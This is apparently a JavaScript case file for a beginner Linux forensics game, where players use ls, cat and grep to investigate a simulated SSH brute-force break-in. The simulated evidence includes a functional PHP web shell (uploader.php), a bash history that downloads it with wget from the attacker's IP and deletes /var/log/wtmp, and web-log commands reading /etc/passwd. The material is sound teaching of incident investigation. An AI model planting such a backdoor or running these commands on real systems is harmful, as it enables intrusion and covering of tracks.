// CASE 1 (EASY): Operation Null
// A brute-force SSH attack, a hidden bash history and a PHP backdoor.
(() => {
const HOME = '/home/detective';
const IP = '198.51.100.42';

CASES.push({
    id: 'operation-null',
    title: 'Operation Null',
    icon: '💻',
    difficulty: 'easy',
    xp: 100,
    hintCost: 0,
    summary: 'A web server was broken into overnight. Find the hacker\'s IP, the account they cracked and the backdoor they left behind.',
    skills: ['ls', 'cd', 'cat', 'grep', 'ls -a'],
    host: 'sec-node-04',
    user: 'detective',
    home: HOME,
    date: 'Fri Oct  2 09:15:42 UTC 2026',
    intro: [
        '\x1b[1mWelcome, \x1b[93mDetective\x1b[0m\x1b[1m. This server was hacked last night.\x1b[0m',
        'Start by reading your case file.'
    ],

    files: {
        [`${HOME}/case_file.txt`]: [
            '==================== CASE FILE #0042 ====================',
            ' TO:      Detective (that\'s you!)',
            ' FROM:    SecureCorp IT Department',
            ' SUBJECT: Operation Null',
            '',
            ' Last night (2 October) someone broke into this server.',
            ' Our website started acting strangely at about 3am.',
            '',
            ' We need you to find out:',
            '   1. The IP address the attacker came from',
            '   2. Which user account they broke into',
            '   3. The name of the backdoor file they left behind',
            '   4. Which log file they deleted to cover their tracks',
            '',
            ' Linux keeps its logs in /var/log - start there.',
            ' Good luck, detective.',
            '=========================================================='
        ].join('\n'),

        '/home/guest/.bash_history': [
            'whoami', 'ls -la', 'sudo bash', 'cd /var/www/html',
            `wget http://${IP}/uploader.php`, 'chmod +x uploader.php', 'ls -l',
            'crontab -e', 'rm -f /var/log/wtmp', 'exit'
        ].join('\n'),
        '/home/guest/.profile': '# ~/.profile: run when guest logs in\nexport PATH="$HOME/bin:$PATH"',

        '/home/alice/notes.txt': [
            'Server to-do list',
            '-----------------',
            '[x] Update the website',
            '[x] Set up nightly backups',
            '[ ] Delete the \'guest\' account - its password is just "guest123" !!',
            '[ ] Take \'guest\' out of the sudo group (it can become root!)'
        ].join('\n'),

        '/var/log/auth.log': [
            'Oct  2 01:14:07 sec-node-04 sshd[1101]: Accepted publickey for alice from 10.0.0.15 port 51022 ssh2',
            'Oct  2 01:14:07 sec-node-04 sshd[1101]: pam_unix(sshd:session): session opened for user alice',
            'Oct  2 01:52:40 sec-node-04 sshd[1101]: pam_unix(sshd:session): session closed for user alice',
            'Oct  2 02:31:55 sec-node-04 sshd[1150]: Failed password for alice from 10.0.0.15 port 51388 ssh2',
            'Oct  2 02:32:03 sec-node-04 sshd[1150]: Accepted password for alice from 10.0.0.15 port 51388 ssh2',
            'Oct  2 02:32:03 sec-node-04 sshd[1150]: pam_unix(sshd:session): session opened for user alice',
            'Oct  2 02:40:18 sec-node-04 sshd[1150]: pam_unix(sshd:session): session closed for user alice',
            'Oct  2 02:47:12 sec-node-04 sshd[1188]: Failed password for invalid user test from 203.0.113.9 port 40112 ssh2',
            `Oct  2 02:58:03 sec-node-04 sshd[1201]: Failed password for root from ${IP} port 52101 ssh2`,
            `Oct  2 02:58:05 sec-node-04 sshd[1202]: Failed password for root from ${IP} port 52104 ssh2`,
            `Oct  2 02:58:08 sec-node-04 sshd[1203]: Failed password for root from ${IP} port 52107 ssh2`,
            `Oct  2 02:59:41 sec-node-04 sshd[1207]: Failed password for invalid user admin from ${IP} port 52118 ssh2`,
            `Oct  2 02:59:44 sec-node-04 sshd[1208]: Failed password for invalid user admin from ${IP} port 52121 ssh2`,
            `Oct  2 03:01:10 sec-node-04 sshd[1215]: Failed password for alice from ${IP} port 52140 ssh2`,
            `Oct  2 03:01:13 sec-node-04 sshd[1216]: Failed password for alice from ${IP} port 52143 ssh2`,
            `Oct  2 03:03:27 sec-node-04 sshd[1224]: Failed password for guest from ${IP} port 52170 ssh2`,
            `Oct  2 03:03:30 sec-node-04 sshd[1225]: Failed password for guest from ${IP} port 52173 ssh2`,
            `Oct  2 03:04:52 sec-node-04 sshd[1236]: Failed password for guest from ${IP} port 52199 ssh2`,
            `Oct  2 03:05:01 sec-node-04 sshd[1238]: Accepted password for guest from ${IP} port 52210 ssh2`,
            'Oct  2 03:05:01 sec-node-04 sshd[1238]: pam_unix(sshd:session): session opened for user guest',
            'Oct  2 03:06:30 sec-node-04 sudo:    guest : TTY=pts/1 ; PWD=/home/guest ; USER=root ; COMMAND=/bin/bash',
            'Oct  2 03:21:17 sec-node-04 sshd[1238]: pam_unix(sshd:session): session closed for user guest',
            'Oct  2 08:30:12 sec-node-04 sshd[1402]: Accepted publickey for alice from 10.0.0.15 port 50911 ssh2',
            'Oct  2 08:30:12 sec-node-04 sshd[1402]: pam_unix(sshd:session): session opened for user alice'
        ].join('\n'),

        '/var/log/syslog': [
            'Oct  2 00:00:01 sec-node-04 CRON[998]: (root) CMD (/usr/local/bin/backup.sh)',
            'Oct  2 01:00:01 sec-node-04 CRON[1088]: (root) CMD (/usr/local/bin/backup.sh)',
            'Oct  2 02:00:01 sec-node-04 CRON[1140]: (root) CMD (/usr/local/bin/backup.sh)',
            'Oct  2 03:00:01 sec-node-04 CRON[1190]: (root) CMD (/usr/local/bin/backup.sh)',
            `Oct  2 03:09:12 sec-node-04 kernel: [UFW ALLOW] IN=eth0 SRC=10.0.0.4 DST=${IP} PROTO=TCP DPT=80`,
            'Oct  2 03:12:44 sec-node-04 crontab[1291]: (root) REPLACE (root)',
            'Oct  2 03:15:01 sec-node-04 CRON[1300]: (root) CMD (php /var/www/html/uploader.php)',
            'Oct  2 03:18:52 sec-node-04 systemd-logind: file /var/log/wtmp removed',
            'Oct  2 03:20:01 sec-node-04 CRON[1310]: (root) CMD (php /var/www/html/uploader.php)',
            'Oct  2 04:00:01 sec-node-04 CRON[1388]: (root) CMD (/usr/local/bin/backup.sh)',
            'Oct  2 04:00:01 sec-node-04 CRON[1389]: (root) CMD (php /var/www/html/uploader.php)'
        ].join('\n'),

        '/var/log/apache2/access.log': [
            '10.0.0.15 - - [02/Oct/2026:01:20:11 +0000] "GET /index.html HTTP/1.1" 200 1043',
            '10.0.0.22 - - [02/Oct/2026:02:10:45 +0000] "GET /about.html HTTP/1.1" 200 877',
            `${IP} - - [02/Oct/2026:03:10:02 +0000] "GET /uploader.php HTTP/1.1" 200 12`,
            `${IP} - - [02/Oct/2026:03:10:30 +0000] "GET /uploader.php?cmd=whoami HTTP/1.1" 200 5`,
            `${IP} - - [02/Oct/2026:03:11:04 +0000] "GET /uploader.php?cmd=cat+/etc/passwd HTTP/1.1" 200 1290`,
            '10.0.0.15 - - [02/Oct/2026:08:31:40 +0000] "GET /index.html HTTP/1.1" 200 1043'
        ].join('\n'),

        '/var/www/html/index.html': '<html>\n  <h1>Welcome to SecureCorp!</h1>\n  <p>The most secure company in Brighton.</p>\n</html>',
        '/var/www/html/about.html': '<html>\n  <h1>About us</h1>\n  <p>We have never been hacked. Ever.</p>\n</html>',
        '/var/www/html/uploader.php': [
            '<?php',
            '// =============================================',
            '//   uploader.php   --  "totally not a backdoor"',
            '//   lets me run commands from my web browser >:)',
            '//   signed: gh0st_byte',
            '// =============================================',
            "if (isset($_GET['cmd'])) {",
            "    echo shell_exec($_GET['cmd']);",
            '}',
            '?>'
        ].join('\n'),

        '/etc/passwd': [
            'root:x:0:0:root:/root:/bin/bash',
            'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin',
            'alice:x:1001:1001:Alice (IT admin):/home/alice:/bin/bash',
            'guest:x:1002:1002:Guest account:/home/guest:/bin/bash',
            'detective:x:1003:1003:Investigator:/home/detective:/bin/bash'
        ].join('\n'),
        '/etc/hosts': '127.0.0.1   localhost\n10.0.0.4    sec-node-04\n10.0.0.15   alice-laptop',
        '/etc/hostname': 'sec-node-04'
    },
    dirs: ['/root', '/tmp'],
    meta: {
        '/var/www/html/uploader.php':   { mode: '-rwxr-xr-x', owner: 'root',   date: 'Oct  2 03:09' },
        '/home/guest/.bash_history':    { mode: '-rw-------', owner: 'guest',  date: 'Oct  2 03:21' },
        '/var/log/auth.log':            { mode: '-rw-r-----', owner: 'syslog', group: 'adm', date: 'Oct  2 08:30' },
        '/var/log/syslog':              { mode: '-rw-r-----', owner: 'syslog', group: 'adm', date: 'Oct  2 04:00' },
        '/var/log/apache2/access.log':  { owner: 'root', date: 'Oct  2 08:31' },
        [`${HOME}/case_file.txt`]:       { date: 'Oct  2 09:00' }
    },

    missions: [
        {
            id: 'look', title: 'Look around', tutorial: true,
            story: "You've just logged in to the hacked server. Every good detective starts by looking around. What's in your folder?",
            task: 'List the files in your current folder.',
            tools: ['ls'],
            hints: ['The command to list files is only two letters: <code>l</code> and <code>s</code>.'],
            try: ['ls'],
            learn: '<code>ls</code> means <b>list</b>. It shows the files and folders where you are right now.',
            done: e => e.type === 'ls'
        },
        {
            id: 'case', title: 'Read your case file', tutorial: true,
            story: "There's a file waiting for you. Open it to read your briefing.",
            task: 'Show what\'s inside <code>case_file.txt</code>.',
            tools: ['cat'],
            hints: ['Type <code>cat</code>, a space, then the file name. Lazy trick: type <code>cat ca</code> and press <kbd>Tab</kbd>!'],
            try: ['cat case_file.txt'],
            learn: '<code>cat</code> prints a whole file to the screen. And <kbd>Tab</kbd> finishes names for you, so you don\'t make typos.',
            done: e => e.type === 'read' && e.path === HOME + '/case_file.txt'
        },
        {
            id: 'logs', title: 'Go to the log folder', tutorial: true,
            story: 'Linux keeps a diary of everything that happens: every login, every error, every program run. These diaries are called <b>logs</b> and they live in <code>/var/log</code>.',
            task: 'Move into <code>/var/log</code> and list what\'s inside.',
            tools: ['cd', 'ls', 'pwd'],
            hints: ['Use <code>cd</code> (change directory) to move, then <code>ls</code> to look.'],
            try: ['cd /var/log', 'ls'],
            learn: '<code>cd</code> means <b>change directory</b>. A path starting with <code>/</code> starts from the very top of the computer. Lost? <code>pwd</code> tells you where you are.',
            done: e => e.type === 'ls' && e.path === '/var/log'
        },
        {
            id: 'failed', title: 'Spot the password-guessing attack',
            story: '<code>auth.log</code> records every login attempt. A hacker guessing passwords leaves lots of <b>Failed password</b> lines. It\'s a long file, so search it instead of reading it all.',
            task: 'Search <code>auth.log</code> for failed logins. Which IP address keeps coming up?',
            tools: ['grep', 'cat'],
            hints: [
                'You could <code>cat auth.log</code>, but <code>grep</code> is faster: it only shows lines that contain the word you\'re looking for.',
                'Search for the word <code>Failed</code> inside <code>auth.log</code>. Capital letters matter!',
                'Look at the numbers after the word "from". That\'s the IP address. One of them shows up far more than the others.'
            ],
            try: ['grep "Failed" /var/log/auth.log'],
            learn: '<code>grep</code> is the detective\'s magnifying glass 🔍. It filters a huge file down to just the lines that match.',
            clue: 'One IP address failed again and again.',
            evidence: ['ip'],
            nudge: e => e.type === 'read' && e.path === '/var/log/auth.log' &&
                'That\'s a LOT of lines to read! Detectives use grep to show only the lines they need. Try: grep "Failed" /var/log/auth.log',
            done: e => e.type === 'grep' && e.lines.some(l => l.includes('Failed password') && l.includes(IP))
        },
        {
            id: 'accepted', title: 'Find the break-in',
            story: 'That\'s a lot of wrong guesses... but did the hacker <i>eventually</i> get one right? A successful login says <b>Accepted</b>.',
            task: 'Search <code>auth.log</code> for successful logins. Which account did the attacker\'s IP get into?',
            tools: ['grep'],
            hints: [
                'Same trick as before, but search for <code>Accepted</code> instead.',
                'Ignore Alice: <code>10.0.0.15</code> is a computer inside the office. Find the Accepted line from the attacker\'s IP.'
            ],
            try: ['grep "Accepted" /var/log/auth.log'],
            learn: 'Lots of failures followed by a success, all from a strange IP, is the classic sign of a <b>brute-force attack</b>. 🚨',
            clue: 'You found the account they broke into.',
            evidence: ['user'],
            done: e => e.type === 'grep' && e.lines.some(l => l.includes('Accepted password for guest'))
        },
        {
            id: 'hidden', title: "Search the intruder's home",
            story: 'The hacker logged in as <b>guest</b>. Every user has a home folder inside <code>/home</code>. Go and look, but be careful: it might <i>look</i> empty...',
            task: 'Go to the guest user\'s home folder and reveal any <b>hidden</b> files.',
            tools: ['cd', 'ls'],
            hints: [
                'The folder is <code>/home/guest</code>.',
                '<code>ls</code> shows nothing? In Linux, files whose names start with a dot are hidden. <code>ls</code> has an option that shows <b>a</b>ll files.',
                'Try <code>ls -a</code>.'
            ],
            try: ['cd /home/guest', 'ls -a'],
            learn: 'Files starting with <code>.</code> are <b>hidden</b>. <code>ls -a</code> shows <b>a</b>ll of them. Hackers love hiding things this way!',
            done: e => e.type === 'ls' && e.path === '/home/guest' && e.all
        },
        {
            id: 'history', title: "Read the hacker's footprints",
            story: 'Bash quietly saves every command a user types into a file called <code>.bash_history</code>. The hacker forgot to delete it! 😈',
            task: 'Read the guest user\'s <code>.bash_history</code>. Which file did they download, and which log did they delete?',
            tools: ['cat'],
            hints: [
                'Use <code>cat</code> to read the hidden file you just found.',
                'Hidden files still work with <kbd>Tab</kbd>: type <code>cat .b</code> and press <kbd>Tab</kbd>.'
            ],
            try: ['cat /home/guest/.bash_history'],
            learn: 'Hackers delete logs to hide, but there\'s almost always another trace somewhere. That\'s why investigators check <i>everything</i>.',
            clue: 'Two clues: the file they downloaded (wget) and the log they deleted (rm).',
            evidence: ['backdoor', 'deleted'],
            done: e => e.type === 'read' && e.path === '/home/guest/.bash_history'
        },
        {
            id: 'backdoor', title: 'Inspect the backdoor',
            story: 'The history shows the hacker went to <code>/var/www/html</code>, the folder where the website lives. Let\'s see what they left behind.',
            task: 'Find the backdoor file and read it. Can you spot the hacker\'s secret codename?',
            tools: ['ls', 'cat', 'find'],
            hints: [
                'Go to <code>/var/www/html</code> and list it.',
                '<code>ls -l</code> shows <b>l</b>ong details, including when each file was changed. Which file changed in the middle of the night?',
                'Read that file with <code>cat</code>.'
            ],
            try: ['ls -l /var/www/html', 'cat /var/www/html/uploader.php'],
            learn: 'A <b>backdoor</b> is a secret way back in. This one lets the hacker run commands from a web browser, even after the password is changed!',
            clue: 'The hacker signed their work! That\'s bonus evidence ⭐',
            evidence: ['codename'],
            done: e => e.type === 'read' && e.path === '/var/www/html/uploader.php'
        },
        {
            id: 'report', title: 'File your report', final: true,
            story: 'You\'ve got everything you need. Time to write it up.',
            task: 'Answer any evidence questions that are still open to close the case.',
            tools: [],
            hints: [
                'All the answers are in output you\'ve already seen. Scroll up in the terminal!',
                'Press <kbd>↑</kbd> in the terminal to bring back old commands and run them again.'
            ],
            done: () => false
        }
    ],

    evidence: [
        {
            id: 'ip', label: '1. Attacker\'s IP address', ph: 'e.g. 192.0.2.10',
            check: v => v === IP,
            tip: 'Search /var/log/auth.log for "Failed". Which IP appears again and again?',
            tips: {
                '203.0.113.9': 'That IP only failed once (probably someone making a typo). Look for one that failed LOTS of times.',
                '10.0.0.15': 'That\'s Alice. She works here! 10.0.0.x addresses are inside the office.'
            }
        },
        {
            id: 'user', label: '2. Account they broke into', ph: 'e.g. bob',
            check: v => v === 'guest',
            tip: 'Search auth.log for "Accepted". Which user did the attacker\'s IP log in as?',
            tips: {
                root: 'They TRIED root, but every attempt failed. Look for the "Accepted" line.',
                alice: 'Alice logs in from 10.0.0.15, an office computer. Check the attacker\'s IP.',
                admin: 'There\'s no admin account ("invalid user"). Look for the "Accepted" line.'
            }
        },
        {
            id: 'backdoor', label: '3. Backdoor file name', ph: 'e.g. script.sh',
            check: v => v.split('/').pop() === 'uploader.php',
            tip: 'Read the hidden history file in the guest user\'s home folder. What did they download?'
        },
        {
            id: 'deleted', label: '4. Log file they deleted', ph: 'e.g. kern.log',
            check: v => v.split('/').pop() === 'wtmp',
            tip: 'Look for an "rm" (remove) command in the hacker\'s history.'
        },
        {
            id: 'count', label: 'How many times did the attacker fail to log in?', ph: 'a number', bonus: true,
            check: v => v === '10',
            tip: 'Count the "Failed" lines from the attacker\'s IP only. See Bonus challenge 1 for a shortcut!'
        },
        {
            id: 'codename', label: 'Hacker\'s codename', ph: '???', bonus: true,
            check: v => v.includes('gh0st') || v.includes('ghost'),
            tip: 'Hackers sometimes sign their work. Read the backdoor file.'
        }
    ],

    bonus: [
        { title: 'Count the attacks.', text: 'The <code>|</code> (pipe) sends one command\'s output into another. How many times did the attacker fail to log in?',
          cmd: `grep "${IP}" /var/log/auth.log | grep -c "Failed"` },
        { title: 'Follow the trail everywhere.', text: '<code>grep -r</code> searches every file inside a folder. Where else did the attacker\'s IP show up?',
          cmd: `grep -r "${IP}" /var/log` },
        { title: 'What did they do with the backdoor?', text: 'Web servers keep their own log. What commands did the hacker send?',
          cmd: 'cat /var/log/apache2/access.log' },
        { title: 'How did this happen?', text: 'The admin, Alice, left some notes in her home folder. What mistake made the break-in possible?' }
    ]
});
})();
